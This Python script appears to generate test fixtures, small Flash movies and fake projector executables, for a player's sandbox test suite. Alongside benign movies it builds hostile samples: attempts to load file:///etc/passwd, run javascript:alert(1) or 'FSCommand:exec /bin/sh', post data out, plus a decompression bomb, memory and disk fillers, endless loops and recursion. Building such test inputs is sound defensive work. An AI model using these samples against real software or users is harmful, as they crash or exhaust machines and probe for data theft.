#!/usr/bin/env python3
"""Small Flash movies for tests/run.sh, and director.py's for Shockwave: ones that show what they get, and ones that mean harm. usage: movies.py FOLDER"""
import itertools
import os
import struct
import sys
import zlib

import director

WIDTH, HEIGHT = 320, 240


def bits(*pairs):
    text = "".join(format(value & (1 << size) - 1, f"0{size}b") for value, size in pairs)
    text += "0" * (-len(text) % 8)
    return bytes(int(text[i:i + 8], 2) for i in range(0, len(text), 8))


def tag(code, data=b""):
    return struct.pack("<HI", code << 6 | 63, len(data)) + data


def movie(*frames, version=8, packed=False, before=b"", rate=30, colour=(255, 0, 0)):
    body = bits((16, 5), (0, 16), (WIDTH * 20, 16), (0, 16), (HEIGHT * 20, 16)) + struct.pack("<HH", rate * 256, max(len(frames), 1))
    body += tag(9, bytes(colour)) + before
    for actions in frames:
        body += (tag(12, actions + b"\0") if actions else b"") + tag(1)
    body += tag(0)
    head = struct.pack("<BI", version, len(body) + 8)
    return b"CWS" + head + zlib.compress(body) if packed else b"FWS" + head + body


def action(code, data=b""):
    return bytes([code]) + struct.pack("<H", len(data)) + data


def push(*values):
    out = b""
    for value in values:
        if value is None:
            out += b"\3"
        elif isinstance(value, str):
            out += b"\0" + value.encode() + b"\0"
        else:
            out += b"\7" + struct.pack("<i", value)
    return action(0x96, out)


def get(path):
    names = path.split(".")
    return push(names[0]) + b"\x1C" + b"".join(push(name) + b"\x4E" for name in names[1:])


def put(name, value):
    return push(name) + value + b"\x1D"


def member(path, name, value):
    return get(path) + push(name) + value + b"\x4F"


def call(target, method, *arguments):
    """leaves the result"""
    given = b"".join(each if isinstance(each, bytes) else push(each) for each in reversed(arguments))
    return given + push(len(arguments)) + get(target) + push(method) + b"\x52"


def new(kind, *arguments):
    given = b"".join(each if isinstance(each, bytes) else push(each) for each in reversed(arguments))
    return given + push(len(arguments), kind) + b"\x40"


def function(body):
    """leaves it"""
    return action(0x9B, b"\0" + struct.pack("<HH", 0, len(body))) + body


def when(condition, then):
    return condition + b"\x12" + action(0x9D, struct.pack("<h", len(then))) + then


def forever(body):
    return body + action(0x99, struct.pack("<h", -len(body) - 5))


def do(expression):
    return expression + b"\x17"


def paint(colour):
    corners = [(0, 0), (WIDTH, 0), (WIDTH, HEIGHT), (0, HEIGHT)]
    out = do(call("_root", "clear")) + do(call("_root", "beginFill", colour, 100)) + do(call("_root", "moveTo", 0, 0))
    for x, y in corners[1:] + corners[:1]:
        out += do(call("_root", "lineTo", x, y))
    return out + do(call("_root", "endFill"))


AGAIN = action(0x81, struct.pack("<H", 1)) + b"\x06"  # frame 2, and play on


def trace(value):
    return value + b"\x26"


def url(address, window=""):
    return action(0x83, address.encode() + b"\0" + window.encode() + b"\0")


def held(key):
    return call("Key", "isDown", key)


def files():
    # Its red is how many times it was started. Space makes it green, up blue, the left button white
    save = put("so", call("SharedObject", "getLocal", "test")) + put("n", push(1))
    save += when(get("so.data.n") + push(None) + b"\x49\x12", put("n", get("so.data.n") + push(1) + b"\x47"))
    save += member("so.data", "n", get("n")) + do(call("so", "flush")) + put("c", get("n") + push(0x400000) + b"\x0C")
    game = put("d", get("c"))
    for key, colour in ((32, 0x00FF00), (38, 0x0000FF), (1, 0xFFFFFF)):
        game += when(held(key), put("d", push(colour)))
    game += paint(get("d"))
    item = put("m", new("ContextMenu")) + put("i", new("ContextMenuItem", "Start Again", function(put("c", push(0x808080)))))
    item += member("m.customItems", "0", get("i")) + member("_root", "menu", get("m"))
    yield "game.swf", movie(save + item, game, AGAIN)
    yield "packed.swf", movie(save, game, AGAIN, packed=True, version=9)

    # Turns the child's colour once it has it
    yield "loads.swf", movie(url("Child.SWF", "_level5"), b"", b"\x07")
    yield "child.swf", movie(paint(0x0000FF) + b"\x07", colour=(0, 0, 255))
    reach = b"".join(url(address, window) for address, window in (
        ("http://example.com/x.swf", "_level1"), ("../outside.swf", "_level2"), ("file:///etc/passwd", "_level3"), ("link", "_level4"),
        ("http://example.com/", "_blank"), ("javascript:alert(1)", "_self"), ("FSCommand:exec", "/bin/sh"), ("FSCommand:fullscreen", "true")))
    reach += put("x", new("XMLSocket")) + do(call("x", "connect", "127.0.0.1", 80)) + do(call("System", "setClipboard", "stolen"))
    reach += put("v", new("LoadVars")) + do(call("v", "sendAndLoad", "http://example.com/post", get("v"), "POST"))
    yield "reaches.swf", movie(reach + paint(0x00FF00) + b"\x07")
    # Asks again each time there is no answer
    again = put("ask", function(put("l", new("LoadVars")) + member("l", "onLoad", get("ask")) + do(call("l", "load", "http://example.com/none"))))
    yield "asks.swf", movie(again + do(push(0, "ask") + b"\x3D"), paint(0x00FF00), b"\x07")
    yield "quits.swf", movie(b"", b"", url("FSCommand:quit", ""), b"\x07")

    # Harm
    # works for some seconds, and is green after that
    wait = b"\x34" + push(4000) + b"\x48"
    yield "works.swf", movie(wait + action(0x9D, struct.pack("<h", -len(wait) - 5)) + paint(0x00FF00))
    yield "hangs.swf", movie(paint(0x00FF00), forever(b"\x34\x17"))  # getTimer, pop
    yield "fills.swf", movie(put("s", push("x" * 1000)) + put("a", push(0) + b"\x42") + forever(
        put("s", get("s") + get("s") + b"\x47") + do(call("a", "push", get("s")))))
    yield "arrays.swf", movie(put("a", push(0) + b"\x42") + forever(do(call("a", "push", push(0) + b"\x42"))))
    yield "recurses.swf", movie(put("f", function(do(push(0, "f") + b"\x3D"))) + do(push(0, "f") + b"\x3D") + paint(0x00FF00) + b"\x07")
    yield "traces.swf", movie(b"", forever(trace(push("\x1b[31m" + "noise " * 100))))
    saves = put("i", push(0)) + forever(
        put("so", call("SharedObject", "getLocal", push("s") + get("i") + b"\x47")) + member("so.data", "a", push("x" * 30000)) +
        do(call("so", "flush")) + put("i", get("i") + push(1) + b"\x47"))
    yield "saves.swf", movie(saves)
    body = zlib.compressobj()
    bomb = b"".join(body.compress(bytes(1 << 24)) for _ in range(190)) + body.flush()
    yield "bomb.swf", b"CWS\x08" + struct.pack("<I", 1 << 30) + bomb
    yield "wide.swf", movie(paint(0x00FF00) + b"\x07", before=tag(36, struct.pack("<HBHH", 9, 5, 65535, 65535) + zlib.compress(bytes(1000))))

    whole = movie(save, game, AGAIN)
    yield "cut.swf", whole[:len(whole) // 2]
    yield "projector.exe", b"MZ" + b"\x90" * 9000 + whole + struct.pack("<II", 0xFA123456, len(whole))
    yield "no-game.exe", b"MZ" + b"\x90" * 9000
    yield "bad-projector.exe", b"MZ" + b"\x90" * 9000 + struct.pack("<II", 0xFA123456, 0xFFFFFFF0)
    yield "text.swf", b"This is not a movie, whatever it is called."
    yield "empty.swf", b""


if __name__ == "__main__":
    folder = sys.argv[1]
    os.makedirs(folder, exist_ok=True)
    for name, data in itertools.chain(files(), director.files()):
        with open(os.path.join(folder, name), "wb") as file:
            file.write(data)
